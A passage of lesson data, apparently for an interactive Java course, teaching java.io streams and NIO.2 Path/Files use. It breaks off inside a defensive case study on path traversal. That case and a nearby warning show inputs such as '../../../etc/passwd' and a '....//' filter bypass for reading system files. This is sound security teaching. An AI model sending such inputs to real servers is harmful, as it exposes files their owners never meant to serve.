import { lesson } from '../mk.js';
export default {
'io-streams': lesson({
  min: 22,
  learn: ['Separate byte streams (`InputStream`/`OutputStream`) from character streams (`Reader`/`Writer`) and bridge them with a charset', 'Explain why `read()` returns an `int` and write the standard read loops correctly', 'Build a stream by stacking decorators: buffering, data types, compression', 'Measure what buffering saves, and know when data really reaches the file (`flush`, `close`, `fsync`)', 'Close streams safely with try-with-resources, including the outermost-only rule', 'Use the modern one-liners: `readAllBytes`, `readNBytes`, `transferTo`'],
  met: ['Unit', 'Buffered', 'Source calls'],
  boxes: [['src', 'Source / sink', 'server', 'file · socket · byte[]'], ['bytes', 'Byte stream', 'layers', 'InputStream · OutputStream'], ['buf', 'Buffer', 'bolt', '8192 bytes by default'], ['chars', 'Character stream', 'code', 'Reader · Writer + charset']],
  extra: { mem: { k: 'chips', x: 500, y: 320, w: 860, l: '“Zoë €5” AS BYTES AND AS CHARS', c: ['chars  Z  o  ë  ␣  €  5                 6 chars', 'UTF-8  5a 6f  c3 ab  20  e2 82 ac  35    9 bytes'] } },
  steps: [
    { tag: 'SETUP', n: 'The question', h: 'A file is bytes; your program wants text, numbers and objects',
      p: ['Disks and sockets know only **bytes**. Your program wants characters, lines, integers or records. `java.io` (Java 1.0, extended in 1.1) solves that with small classes that you stack: one talks to the device, one buffers, one converts. The hierarchy looks enormous on a class diagram, but it has only four roots and one idea, which is composition.',
        'Interviewers use this topic to check fundamentals: the difference between `InputStream` and `Reader`, why buffering matters, who closes what, and which design pattern it is (**decorator**). In daily work you often call `Files.readString` instead, but the moment data is large, arrives from a socket, or is compressed, you are back to streams. Do not confuse them with `java.util.stream`: the two share only the name.'],
      c: ['key', 'Four roots: InputStream and OutputStream for bytes, Reader and Writer for characters. Everything else is composition.'], on: ['src', 'bytes', 'chars'], o: { mem: { hl: [0, 1] } }, note: 'new BufferedReader(new InputStreamReader(new FileInputStream("a.txt"), UTF_8))', m: ['byte', 'no', '-'], v: 'Java 1.0' },
    { tag: 'THEORY', n: 'The read loop', h: 'Why `read()` returns an `int`, and the loop everybody must know',
      p: ['`InputStream.read()` returns the next byte as an `int` from **0 to 255**, or **-1** at the end of the stream. It cannot return `byte`, because all 256 byte values are valid data and there would be no value left to mean “end”. Java’s `byte` is signed, so the value 195 becomes -61 once cast; keep the `int` until after the `!= -1` check.',
        'The bulk version, `read(byte[] buf)`, returns **how many** bytes it stored, which may be fewer than the array holds even in the middle of a file or socket. The classic bug is to ignore that count and write the whole array, which appends stale bytes from the previous round. Always use the count: `out.write(buf, 0, n)`. `readFully` and `readNBytes` exist for when you need an exact number.'],
      c: ['warn', '`read(buf)` may return fewer bytes than requested. Process exactly `n` bytes, never `buf.length`.'], on: ['bytes'], f: [['src', 'bytes', 'good', 'n bytes']], o: { mem: { c: ['for (int n; (n = in.read(buf)) != -1; ) out.write(buf, 0, n);   ✓', 'while (in.read(buf) != -1) out.write(buf);                      ✗ stale bytes', 'read() → 195   ·   (byte) 195 → -61'], hl: [0] } }, note: 'read() gives 0..255: 195 171, as bytes: -61 -85   // the two UTF-8 bytes of ë', m: ['byte', 'no', '1 per call'] },
    { tag: 'CONCEPT', n: 'Characters', h: '`Reader` and `Writer` = bytes plus a charset',
      p: ['A `Reader` delivers UTF-16 `char` values. `InputStreamReader` is the **bridge**: it pulls bytes from an `InputStream` and decodes them with a charset; `OutputStreamWriter` does the reverse. In UTF-8 one character takes one to four bytes, so “Zoë €5” is 6 chars but 9 bytes. Casting bytes to `char` yourself works only for ASCII, and cutting a byte array at an arbitrary position can split a character in half.',
        '`FileReader` and `FileWriter` are shortcuts. Before Java 11 they had no charset parameter and silently used the platform default, a classic source of damaged accents on Windows; since Java 18 the default is UTF-8. State the charset anyway. The rule is simple: images, archives, encrypted data and network protocols are bytes; only text goes through a `Reader`, because decoding binary data as text destroys it.'],
      c: ['key', 'Bytes become characters only through a charset. If you did not name one, you used a default.'], on: ['bytes', 'chars'], f: [['bytes', 'chars', 'good', 'decode UTF-8']], o: { mem: { c: ['chars  Z  o  ë  ␣  €  5                 6 chars', 'UTF-8  5a 6f  c3 ab  20  e2 82 ac  35    9 bytes', 'new String(binary, UTF_8) → � characters, data lost for good'], hl: [0, 1] } }, note: 'new InputStreamReader(in, StandardCharsets.UTF_8)   ·   Files.newBufferedReader(path)  // UTF-8', m: ['char', 'small', '-'] },
    { tag: 'THEORY', n: 'Decorator', h: 'Stacking streams is the decorator pattern',
      p: ['`BufferedInputStream` **is an** `InputStream` and also **wraps** one. It adds a single ability and passes the rest through, so layers combine freely: a buffer around a file, decompression around the buffer, typed reads around that. Without the pattern, Java would need a class for each combination, such as a buffered, compressed file input stream.',
        'Read a chain from the inside out: the innermost stream touches the device, the outermost gives the methods you call. `FilterInputStream` is the base class for your own decorators; the demo uses one to count calls. Other ready-made layers are `GZIPInputStream`, `CipherInputStream`, `DigestInputStream`, `PushbackInputStream` (un-read a byte) and `SequenceInputStream` (join several sources).'],
      c: ['tip', 'Asked for the decorator pattern in the JDK? java.io is the textbook example.'], on: ['src', 'bytes', 'buf'], f: [['src', 'bytes', 'good', ''], ['bytes', 'buf', 'good', 'wraps']], o: { mem: { c: ['new DataInputStream(', '    new GZIPInputStream(', '        new BufferedInputStream(', '            new FileInputStream("data.gz"))))'], hl: [3] } }, note: 'class CountingInput extends FilterInputStream { @Override public int read() { calls++; return super.read(); } }', m: ['byte', 'yes', '-'], hub: [['sys', 'oop-principles']] },
    { tag: 'CONCEPT', n: 'Buffering', h: 'Buffering turns 20,000 system calls into a handful',
      p: ['Every `FileInputStream.read()` is a **system call**: the thread switches into the kernel and back, which costs far more than fetching one byte from memory. `BufferedInputStream` asks the source for up to 8,192 bytes at once and serves your single-byte reads from an array. In the demo, reading 20,000 bytes one at a time makes **20,001** calls to the source without a buffer and **4** with it.',
        'Those four are 8,192 + 8,192 + 3,616 bytes and the final -1. Buffering helps when **you** read or write in small pieces. If you already move 8 KB arrays, an extra `BufferedInputStream` adds nothing. Wrapping a `ByteArrayInputStream` is pointless too, since that data is already in memory. `BufferedReader` does the same for characters and adds `readLine()`.'],
      c: ['key', 'Small reads or writes to a file or socket need a buffer; large array reads already are one.'], on: ['buf', 'src'], o: { mem: { c: ['unbuffered: 20,001 calls to the source', 'buffered:   8192 + 8192 + 3616 + (-1) = 4 calls'], hl: [1] } }, note: 'unbuffered calls 20001, buffered calls 4', m: ['byte', 'yes', '4'] },
    { tag: 'PROBLEM', n: 'Lost output', h: 'The file is empty: data still sitting in the buffer',
      p: ['Buffered output stays in memory until the buffer fills, you call `flush()`, or you `close()`. If a program writes a small report and never closes the writer, the file ends up empty or cut off, and no exception is thrown. The demo shows it: after `writeInt` and `writeUTF`, the sink still holds **0** bytes; after `close()` it holds all 8.',
        '`flush()` only hands the data to the operating system. The OS keeps it in its **page cache** and writes it to disk later, so a power failure can still lose it. Databases and message brokers therefore call `FileChannel.force(true)` (fsync) at commit points. For sockets, forgetting to flush is the classic reason why the other side waits forever for a request you believe you have sent.'],
      c: ['warn', 'flush() reaches the operating system, not the disk. Durability needs FileChannel.force().'], bad: ['buf'], o: { mem: { c: ['write → Java buffer          lost if the program forgets close()', 'flush → OS page cache        lost on power failure', 'force → disk                 durable'], hl: [0, 1, 2] } }, note: 'before flush: 0 bytes   ·   after close: [0, 0, 1, 2, 0, 2, 104, 105]', m: ['byte', 'yes', '0 so far'] },
    { tag: 'SOLUTION', n: 'Closing', h: 'try-with-resources, and close the outermost stream only',
      p: ['An open file uses a **file descriptor**, and the operating system limits how many a process may have. Leaking them ends in “Too many open files”, often hours after the bug ran. On Windows an open stream also blocks deleting or renaming the file. try-with-resources closes on every path, including exceptions, and records a failure in `close()` as a suppressed exception.',
        'Closing a decorator **flushes it and closes the stream it wraps**, so one variable for the outermost layer is usually enough. The exception is a constructor that can fail: `new GZIPInputStream(new FileInputStream(f))` leaks the file stream if the header is not gzip. Declaring the layers as separate resources avoids that. Do not close `System.in` or `System.out`; you did not open them, and they cannot be reopened.'],
      c: ['tip', 'Separate resources are the safest form: each layer is closed even if constructing the next one fails.'], on: ['src', 'bytes', 'buf', 'chars'], o: { mem: { c: ['try (InputStream file = new FileInputStream(f);', '     InputStream gz = new GZIPInputStream(file)) {', '    gz.transferTo(out);', '}   // gz closed first, then file'], hl: [0, 1] } }, note: 'java.io.FileNotFoundException: app.log (Too many open files)', m: ['-', 'flushed', '-'], v: 'Java 7' },
    { tag: 'CONCEPT', n: 'Data streams', h: '`DataOutputStream`: primitives in a fixed binary format',
      p: ['`DataOutputStream` writes Java primitives in a portable, **big-endian** layout: `writeInt(258)` produces the bytes `0, 0, 1, 2` on every machine. `writeUTF` writes a two-byte length and then a slightly modified UTF-8, and rejects strings over 65,535 bytes. `DataInputStream` reads the values back, and must do so in exactly the same order, since the bytes carry no type information.',
        'Here the end of data is signalled differently: `readInt()` cannot return -1 to mean “finished”, so it throws **`EOFException`**. This format suits small private files and simple protocols; class files themselves are read this way. For data shared between systems or kept for years, prefer a format with a schema, such as JSON, Protobuf or Avro. `ObjectOutputStream` goes further, and the next module explains its dangers.'],
      c: ['key', 'read() ends with -1, readLine() with null, readInt() with EOFException: three conventions to remember.'], on: ['bytes', 'buf'], o: { mem: { c: ['writeInt(258)  → 00 00 01 02', 'writeUTF("hi") → 00 02 68 69   (length, then bytes)', 'readByte() at the end → EOFException'], hl: [0, 1, 2] } }, note: 'after close: [0, 0, 1, 2, 0, 2, 104, 105]  →  258 hi', m: ['typed', 'yes', '-'] },
    { tag: 'CONCEPT', n: 'Text tools', h: '`BufferedReader`, `PrintWriter` and the line-ending question',
      p: ['`BufferedReader.readLine()` returns a line **without** its terminator and `null` at the end; it accepts `\\n`, `\\r` and `\\r\\n`. `lines()` gives the same as a lazy `Stream<String>`. For output, `BufferedWriter.newLine()` and `println` use the platform separator, so the same program writes different files on Windows and Linux. Formats with a defined line ending, such as HTTP or CSV, should write it explicitly.',
        '`PrintWriter` and `PrintStream` never throw `IOException`. They set an internal flag that you must ask for with `checkError()`, so a full disk goes unnoticed: use a `BufferedWriter` when the file matters. `Scanner` parses tokens conveniently but is slow on large input, which is why competitive programmers use `BufferedReader` with `StringTokenizer`.'],
      c: ['warn', 'PrintWriter swallows IOExceptions. For files that matter, use BufferedWriter.'], on: ['chars', 'buf'], o: { mem: { c: ['readLine(): "A1,3" (no \\n) … null at the end', 'println → \\r\\n on Windows, \\n on Linux', 'PrintWriter: disk full → no exception, checkError() = true'], hl: [2] } }, note: 'for (String line; (line = br.readLine()) != null; ) total += Integer.parseInt(line.split(",")[1]);', m: ['line', 'yes', '-'] },
    { tag: 'VERSION', n: 'Modern helpers', h: '`readAllBytes`, `readNBytes`, `transferTo`: loops you no longer write',
      p: ['Java 9 added `in.readAllBytes()` and `in.transferTo(out)`, and Java 11 added `in.readNBytes(n)`. `transferTo` replaces the copy loop in one tested line; `Reader.transferTo` followed in Java 10. `InputStream.nullInputStream()` and `OutputStream.nullOutputStream()` (11) are handy in tests and for discarding output.',
        'Mind the memory: `readAllBytes` on a stream from outside loads whatever the sender decides to send, which is an easy way to run out of heap. With untrusted input call `readNBytes(limit + 1)` and reject the request if you received more than the limit. For anything that might be large, use `transferTo` or a loop, because both keep only one small buffer in memory whatever the size.'],
      c: ['tip', '`in.readNBytes(MAX + 1)` followed by a length check is the simplest upload limit.'], on: ['bytes'], o: { mem: { c: ['in.transferTo(out)      constant memory', 'in.readAllBytes()       whole content on the heap', 'in.readNBytes(MAX + 1)  bounded'], hl: [0, 2] } }, note: 'try (in; out) { long copied = in.transferTo(out); }', m: ['byte', 'yes', 'n / 16 KB'], v: 'Java 9' },
    { tag: 'CASE', n: 'Truncated report', h: 'Case: the nightly export is sometimes missing its last lines',
      p: ['A job writes a CSV through `new PrintWriter(new FileWriter(file))`. Most nights the file is complete; sometimes the last few kilobytes are missing. The code calls `close()` at the end of the method, and nothing appears in the log. The cause: a bad row throws an exception **before** `close()` is reached, so the rest of the buffer is never written, and a catch block elsewhere hides the exception.',
        'Three changes fix it for good. try-with-resources closes on every path. `Files.newBufferedWriter(path)` replaces `PrintWriter`, so write errors surface as `IOException`. And the job writes to `export.tmp` and renames it to `export.csv` only after a successful close, so readers see either the complete file or none. That last step, publishing by atomic rename, returns in the next lesson.'],
      c: ['key', 'Write to a temporary name, close, then rename: consumers never see a half-written file.'], bad: ['buf'], on: ['src'], o: { mem: { c: ['row 9,812 throws → close() skipped → buffer lost', 'fix 1: try-with-resources   fix 2: BufferedWriter', 'fix 3: export.tmp → close → rename to export.csv'], hl: [0, 2] } }, note: 'Files.move(tmp, target, ATOMIC_MOVE);   // after the writer is closed', m: ['char', 'lost', '-'] },
    { tag: 'TRADE-OFF', n: 'Which API?', h: '`java.io` streams, `Files` one-liners or channels?',
      p: ['For small files use `Files.readString`, `readAllLines` and `writeString`: one line, UTF-8, always closed. For large text use `Files.newBufferedReader` or `Files.lines`. For large binary data, uploads or transformations such as gzip, use streams with `transferTo`. For random access, memory mapping and non-blocking sockets, use channels and buffers, the topic of the third lesson.',
        'Classic streams are **blocking**: a thread waits inside `read()` until data arrives. That used to limit how many connections a server could handle. Virtual threads (Java 21) make blocking socket reads cheap again, so plain stream code is a good choice for servers once more. File reads are different: on most systems they still occupy the carrier thread, because the OS offers no simple non-blocking alternative.'],
      c: ['key', 'Small file: Files one-liner. Large data: streams. Random access: channels.'], on: ['src', 'bytes', 'buf', 'chars'], o: { mem: { c: ['Files.readString(p)            small text', 'Files.newBufferedReader(p)     large text, line by line', 'in.transferTo(out)             large binary', 'FileChannel                    random access, mapping'], hl: [0, 1, 2, 3] } }, note: 'try (BufferedReader br = Files.newBufferedReader(path)) { … }', m: ['any', 'yes', '-'] },
    { tag: 'RECAP', n: 'Rule table', h: 'Streams in one table',
      p: ['Bytes go through `InputStream` and `OutputStream`, text through `Reader` and `Writer` with an explicit charset. Layers are decorators: the innermost touches the device, the outermost offers the methods. Buffer small operations, trust the count returned by `read(buf)`, and close with try-with-resources, since closing is what writes the final buffer.',
        'For interviews, be ready to explain why `read()` returns an `int`, why `flush()` is not durability, which pattern the package uses, and how copying a 10 GB file needs only a few kilobytes of memory. Next lesson: `Path` and `Files`, the API for everything about files other than their content, and for most content as well.'],
      c: ['key', 'Name the charset, buffer small I/O, use the returned count, close the outermost stream.'], on: ['src', 'bytes', 'buf', 'chars'], o: { mem: { hl: [0, 1] } }, note: 'in.transferTo(out)   ·   try (…) { }   ·   StandardCharsets.UTF_8   ·   force(true)', m: ['byte/char', 'yes', 'few'],
      table: [['Need', 'Use', 'Watch out'], ['Copy a stream', 'in.transferTo(out)', 'close both'], ['Read text lines', 'BufferedReader.readLine()', 'null at the end'], ['Bytes to chars', 'InputStreamReader(in, UTF_8)', 'never omit the charset'], ['Many small reads or writes', 'Buffered*', 'flush or close, or data is lost'], ['Binary primitives', 'DataInputStream / DataOutputStream', 'EOFException; same order'], ['Limit untrusted input', 'readNBytes(max + 1)', 'readAllBytes is unbounded'], ['Durable write', 'FileChannel.force(true)', 'flush is not enough'], ['Own layer', 'extends FilterInputStream', 'override both read methods']] },
  ],
  code: { title: 'JAVA', name: 'Main.java', noviz: true, src: `import java.io.*;
import java.nio.charset.StandardCharsets;
import java.util.*;

public class Main {
    // counts how often the expensive underlying stream is really called
    static class CountingInput extends FilterInputStream {
        int calls;
        CountingInput(InputStream in) { super(in); }
        @Override public int read() throws IOException { calls++; return super.read(); }
        @Override public int read(byte[] b, int off, int len) throws IOException { calls++; return super.read(b, off, len); }
    }

    static int drain(InputStream in) throws IOException {
        int n = 0;
        while (in.read() != -1) n++;                     // one byte at a time
        return n;
    }

    public static void main(String[] args) throws IOException {
        // bytes versus characters
        byte[] utf8 = "Zoë €5".getBytes(StandardCharsets.UTF_8);
        System.out.println(utf8.length + " bytes, " + new String(utf8, StandardCharsets.UTF_8).length() + " chars");
        InputStream raw = new ByteArrayInputStream(utf8);
        raw.skip(2);
        System.out.println("read() gives 0..255: " + raw.read() + " " + raw.read() + ", as bytes: " + utf8[2] + " " + utf8[3]);

        // a Reader decodes bytes into characters
        try (Reader r = new InputStreamReader(new ByteArrayInputStream(utf8), StandardCharsets.UTF_8)) {
            StringBuilder sb = new StringBuilder();
            for (int c; (c = r.read()) != -1; ) sb.append(Integer.toHexString(c)).append(' ');
            System.out.println(sb.toString().trim());
        }

        // buffering: same bytes, far fewer calls to the source
        byte[] data = new byte[20_000];
        CountingInput slow = new CountingInput(new ByteArrayInputStream(data));
        drain(slow);
        CountingInput fast = new CountingInput(new ByteArrayInputStream(data));
        drain(new BufferedInputStream(fast));
        System.out.println("unbuffered calls " + slow.calls + ", buffered calls " + fast.calls);

        // decorators: typed data on top of a buffer on top of bytes
        ByteArrayOutputStream sink = new ByteArrayOutputStream();
        try (DataOutputStream out = new DataOutputStream(new BufferedOutputStream(sink))) {
            out.writeInt(258);
            out.writeUTF("hi");
            System.out.println("before flush: " + sink.size() + " bytes");
        }                                                // close() flushes
        System.out.println("after close: " + Arrays.toString(sink.toByteArray()));
        try (DataInputStream in = new DataInputStream(new ByteArrayInputStream(sink.toByteArray()))) {
            System.out.println(in.readInt() + " " + in.readUTF());
            in.readByte();
        } catch (EOFException e) {
            System.out.println("EOFException at the end");
        }

        // text, line by line
        try (BufferedReader br = new BufferedReader(new StringReader("id,qty\\nA1,3\\nB2,5"))) {
            br.readLine();
            int total = 0;
            for (String line; (line = br.readLine()) != null; ) total += Integer.parseInt(line.split(",")[1]);
            System.out.println("total " + total);
        }
    }
}`, out: `9 bytes, 6 chars
read() gives 0..255: 195 171, as bytes: -61 -85
5a 6f eb 20 20ac 35
unbuffered calls 20001, buffered calls 4
before flush: 0 bytes
after close: [0, 0, 1, 2, 0, 2, 104, 105]
258 hi
EOFException at the end
total 8` },
  quiz: [
    ['Why does `InputStream.read()` return an `int`?', ['For speed', 'So that -1 can mean end of stream while 0–255 are data', 'Because bytes are 32 bits'], 1, 'All 256 byte values are valid data, so the end marker needs a wider type.'],
    ['You write 100 bytes to a `BufferedOutputStream` and never close it. What is in the file?', ['Probably nothing', 'All 100 bytes', 'An exception message'], 0, 'The bytes stay in the 8 KB buffer until flush or close.'],
    ['Which design pattern is `new BufferedInputStream(new FileInputStream(f))`?', ['Factory', 'Adapter', 'Decorator'], 2, 'Same interface, wrapped object, added behaviour. InputStreamReader, in contrast, is an adapter.'],
  ],
  cheat: ['InputStream/OutputStream = bytes; Reader/Writer = chars; InputStreamReader(in, UTF_8) is the bridge.', 'read() → 0..255 or -1; read(buf) → count, possibly short; readLine() → null; readInt() → EOFException.', 'Copy: in.transferTo(out) (9); classic loop: while ((n = in.read(buf)) != -1) out.write(buf, 0, n).', 'Buffered* default 8192; helps only with small reads and writes.', 'flush → OS; close → flush + release; FileChannel.force → disk.', 'Closing the outer stream closes the inner; use separate resources when a wrapper constructor can fail.', 'PrintWriter/PrintStream swallow IOException: checkError().', 'java.io = decorator pattern (FilterInputStream); InputStreamReader = adapter.'],
}),
'files-paths': lesson({
  min: 22,
  learn: ['Treat `Path` as an immutable name and use `resolve`, `relativize`, `normalize` and `resolveSibling`', 'Read and write files with `Files` one-liners, and choose the right `OpenOption`', 'Copy, move and delete correctly, including atomic rename and recursive delete', 'Traverse directories with `list`, `walk`, `find` and `walkFileTree`, closing the streams', 'Read attributes in one call and handle the specific NIO exceptions', 'Prevent path traversal when part of a path comes from a user'],
  met: ['Touches disk', 'Memory', 'Must close'],
  boxes: [['path', 'Path', 'route', 'an immutable name'], ['files', 'Files', 'folder', 'static operations'], ['fs', 'File system', 'server', 'default · zip · in-memory'], ['attr', 'Attributes', 'tag', 'size · times · permissions']],
  extra: { mem: { k: 'chips', x: 500, y: 320, w: 860, l: 'PATH ARITHMETIC (NO DISK ACCESS)', c: ['shop/orders/../reports/jan.csv  .normalize()  → shop/reports/jan.csv', 'shop  .resolve("reports/feb.csv")            → shop/reports/feb.csv', 'shop  .relativize(shop/reports/feb.csv)      → reports/feb.csv', 'shop/a.txt  .resolveSibling("b.txt")         → shop/b.txt'] } },
  steps: [
    { tag: 'SETUP', n: 'The question', h: '`java.io.File` returned `false`; `Files` tells you what went wrong',
      p: ['The old `File` class mixes two jobs, naming a file and operating on it, and it reports failure badly: `file.delete()` returns `false` whether the file is missing, open elsewhere, protected, or a directory that is not empty. `renameTo` behaves differently per platform, and there is no support for symbolic links, real attributes or copying.',
        'Java 7 (**NIO.2**, JSR 203) split the jobs. `Path` is the name; `Files` holds static methods that do the work and throw **specific exceptions**: `NoSuchFileException`, `DirectoryNotEmptyException`, `AccessDeniedException`. Java 8 added lazy streams over lines and directories, Java 11 added `readString` and `writeString`. New code has no reason to use `File` except for old APIs, via `file.toPath()` and `path.toFile()`.'],
      c: ['key', 'Path names a file, Files acts on it. A Path may point to something that does not exist.'], on: ['path', 'files'], f: [['path', 'files', 'good', 'passed to']], o: { mem: { hl: [0, 1, 2, 3] } }, note: 'new File("x").delete() → false (why?)   ·   Files.delete(Path.of("x")) → NoSuchFileException: x', m: ['no', '-', 'no'], v: 'Java 7', hub: [['docker', 'filesystem']] },
    { tag: 'CONCEPT', n: 'Path arithmetic', h: '`resolve`, `relativize`, `normalize`: working with names only',
      p: ['`Path.of("shop", "reports", "jan.csv")` (Java 11; `Paths.get` before) joins the parts with the platform’s separator, so do not build paths with string concatenation. `base.resolve(child)` appends, `base.relativize(other)` computes the route from one to the other, `resolveSibling` swaps the last element, and `getFileName`, `getParent` and `getNameCount` take a path apart. All of them return new objects: `Path` is immutable.',
        '`normalize()` removes `.` and `..` **purely as text**. `toAbsolutePath()` prepends the working directory. Only `toRealPath()` asks the file system: it follows symbolic links and fails if the file does not exist. One surprise to remember: if the argument of `resolve` is **absolute**, the base is dropped and you get the argument alone, which matters for security.'],
      c: ['warn', '`base.resolve("/etc/passwd")` is `/etc/passwd`: an absolute argument replaces the base.'], on: ['path'], dim: ['fs'], o: { mem: { hl: [0, 1, 2, 3] } }, note: 'jan.csv 5 shop/orders/../reports   // getFileName · getNameCount · getParent', m: ['no', '-', 'no'] },
    { tag: 'CONCEPT', n: 'Read & write', h: 'One-liners for small files, streams for large ones',
      p: ['`Files.readString(p)` and `Files.writeString(p, s)` (11), `readAllLines`, `readAllBytes` and `write(p, lines)` open, transfer and close in one call, with **UTF-8** as the default charset in every Java version. They load the entire content, so they suit configuration files and tests, not logs of several gigabytes. Malformed input makes the text readers throw `MalformedInputException` instead of silently inserting replacement characters.',
        'For larger files there are `newBufferedReader`, `newBufferedWriter`, `newInputStream` and `newOutputStream`. Without options, writing means `CREATE, TRUNCATE_EXISTING, WRITE`: an existing file is **emptied**. Use `APPEND` to add, or `CREATE_NEW` to fail if the file already exists; that check and the creation are one atomic step, which makes it usable as a simple lock file.'],
      c: ['warn', 'The default for writing truncates an existing file. Say APPEND or CREATE_NEW when that is not what you want.'], on: ['files'], o: { mem: { c: ['writeString(p, s)                  create or truncate', 'writeString(p, s, APPEND)          fails if missing; add CREATE', 'writeString(p, s, CREATE_NEW)      FileAlreadyExistsException'], hl: [0, 2] } }, note: 'Files.writeString(log, line + "\\n", CREATE, APPEND);', m: ['yes', 'whole file', 'no'], v: 'Java 11' },
    { tag: 'CONCEPT', n: 'Copy & move', h: '`copy`, `move` and the atomic rename trick',
      p: ['`Files.copy(a, b)` throws `FileAlreadyExistsException` if the target exists; pass `REPLACE_EXISTING` to overwrite. Copying a directory creates only an **empty** directory, because `copy` is not recursive. There are also overloads between a path and a stream, such as `Files.copy(inputStream, target)`, the shortest way to save an upload.',
        '`Files.move` within one file system is a rename: instant, whatever the size. Across file systems it becomes copy plus delete. With **`ATOMIC_MOVE`** the rename either happens completely or throws `AtomicMoveNotSupportedException`. That enables a standard pattern: write to a temporary file **in the same directory**, then move it over the target. Readers see the old version or the new one, never half of one.'],
      c: ['key', 'Publish files by writing a temp file in the same directory and moving it with ATOMIC_MOVE.'], on: ['files', 'fs'], f: [['files', 'fs', 'good', 'rename']], o: { mem: { c: ['config.tmp   ← write everything, close', 'move(config.tmp, config.json, ATOMIC_MOVE)', 'readers: old config or new config, never a mix'], hl: [1, 2] } }, note: 'Files.mismatch(a, b) → -1 when equal, otherwise the first differing position (Java 12)', m: ['yes', 'small', 'no'] },
    { tag: 'CONCEPT', n: 'Directories', h: '`list`, `walk`, `find`: lazy streams that hold a directory open',
      p: ['`Files.list(dir)` streams the direct children, `Files.walk(dir)` the whole tree depth-first, with each directory **before** its content, and `Files.find(dir, depth, (path, attrs) -> …)` filters on attributes without a second disk access per file. All are lazy and hold an open directory handle, so each belongs in try-with-resources. The order of siblings is not specified: sort when output must be stable.',
        'Because the streams are lazy, errors during traversal arrive as **`UncheckedIOException`** from the terminal operation; one unreadable subdirectory ends the entire walk. `Files.walkFileTree` with a `SimpleFileVisitor` is the robust alternative: `visitFileFailed` can skip a problem and continue, and `preVisitDirectory` can return `SKIP_SUBTREE` to avoid folders such as `.git` or `node_modules`.'],
      c: ['warn', 'Files.list, walk, find and lines must be closed. Garbage collection does not release the handle in time.'], on: ['files', 'fs'], o: { mem: { c: ['try (Stream<Path> s = Files.walk(root)) {', '    s.filter(Files::isRegularFile).sorted().toList();', '}   → [readme.txt, reports/2026/jan.csv, reports/2026/mar.csv]'], hl: [0] } }, note: 'Files.find(root, 5, (f, a) -> a.isRegularFile() && a.size() > 15)', m: ['yes', 'lazy', 'YES'], v: 'Java 8' },
    { tag: 'CONCEPT', n: 'Lines', h: '`Files.lines` processes a file larger than the heap',
      p: ['`Files.lines(path)` returns a `Stream<String>` that reads as it goes, so counting errors in a 50 GB log needs only a few kilobytes: `lines.filter(l -> l.contains("ERROR")).count()`. `Files.readAllLines` looks similar but returns a `List` with every line in memory. Confusing the two is a frequent cause of `OutOfMemoryError` in batch jobs.',
        'Laziness ends as soon as you collect: `toList()`, `sorted()` or a `groupingBy` with many keys brings the data back into memory. Reduce early instead with `count`, `sum` or a bounded `limit`. Close the stream, because an unclosed one keeps the file open, and on Windows that blocks deleting or renaming it. A charset error inside the file surfaces as `UncheckedIOException` halfway through processing.'],
      c: ['key', 'lines() is lazy and needs closing; readAllLines() is eager and needs memory.'], on: ['files'], o: { mem: { c: ['Files.lines(p)          one buffer in memory, close it', 'Files.readAllLines(p)   List with every line', 'lines.sorted()          lazy no more: loads everything'], hl: [0, 1] } }, note: 'try (Stream<String> lines = Files.lines(log)) { long n = lines.filter(l -> l.contains("ERROR")).count(); }', m: ['yes', '≈ 8 KB', 'YES'], v: 'Java 8' },
    { tag: 'THEORY', n: 'Attributes', h: 'Read attributes once instead of asking five questions',
      p: ['`Files.size`, `isDirectory` and `getLastModifiedTime` each perform a separate **system call**. `Files.readAttributes(p, BasicFileAttributes.class)` fetches size, times and type in a single call, a visible difference on network drives or when scanning a million files. `PosixFileAttributes` adds owner, group and permissions on Linux and macOS, and `DosFileAttributes` the Windows flags.',
        'By default these methods **follow symbolic links**; pass `LinkOption.NOFOLLOW_LINKS` to look at the link itself. `walk` does not follow links unless told to, which protects it from endless cycles. Permissions can be set at creation time with `PosixFilePermissions.asFileAttribute`, so a secret file is never readable by others, not even for a moment. On Windows the POSIX view is missing and throws `UnsupportedOperationException`.'],
      c: ['tip', 'In scans use Files.find or walkFileTree: both hand you the attributes that were already read.'], on: ['attr', 'fs'], o: { mem: { c: ['3 calls: size(p) + isDirectory(p) + getLastModifiedTime(p)', '1 call:  readAttributes(p, BasicFileAttributes.class)', 'rw------- at creation: no window in which others can read'], hl: [1] } }, note: 'Files.createFile(p, PosixFilePermissions.asFileAttribute(PosixFilePermissions.fromString("rw-------")))', m: ['yes', 'tiny', 'no'] },
    { tag: 'PROBLEM', n: 'Check, then act', h: '`if (Files.exists(p))` is out of date as soon as it returns',
      p: ['Between `Files.exists(p)` and the next line, another process can create, delete or replace the file. This is a **time-of-check to time-of-use** race. It causes rare crashes, and in privileged programs security holes, for example when an attacker swaps the file for a symbolic link in that gap. `exists` also returns `false` when it merely lacks permission to look, and `notExists` is not simply its opposite.',
        'The better style is to **act and handle the exception**: call `readString` and catch `NoSuchFileException`, create with `CREATE_NEW`, use `deleteIfExists`, and use `createDirectories`, which does nothing if the directory is already there. Each is one operation, decided by the file system. The specific exception types make that practical, and they all extend `FileSystemException`, which carries the file name.'],
      c: ['warn', 'Replace “exists? then read” with “read, catch NoSuchFileException”: one step, no race.'], bad: ['files'], on: ['fs'], o: { mem: { c: ['if (exists(p)) read(p)        ✗ the file may vanish in between', 'try { read(p) } catch (NoSuchFileException e) { … }   ✓', 'createDirectories · deleteIfExists · CREATE_NEW        ✓ atomic'], hl: [1, 2] } }, note: 'NoSuchFileException · FileAlreadyExistsException · DirectoryNotEmptyException · AccessDeniedException', m: ['yes', '-', 'no'] },
    { tag: 'CASE', n: 'Path traversal', h: 'Security case: `../../etc/passwd` in a download parameter',
      p: ['An endpoint serves `Files.readAllBytes(base.resolve(name))` with `name` from the URL. A request for `../../../etc/passwd` climbs out of the folder, and an absolute name replaces the base entirely. This is **path traversal**, found in every list of common web vulnerabilities. Removing `../` from the string is not a fix: `....//` becomes `../` after the replacement, and encodings offer more ways around it.',
        'Resolve first, then check the result: `Path p = base.resolve(name).normalize(); if (!p.startsWith(base)) reject`, with `base` absolute and normalised. `Path.startsWith` compares whole elements, so `/data/app-secret` does not start with `/data/app`, whereas `String.startsWith` would accept it. If symbolic links may exist in the folder, compare `toRealPath()` results. Better still, never use the user’s name: store files under generated IDs.'],
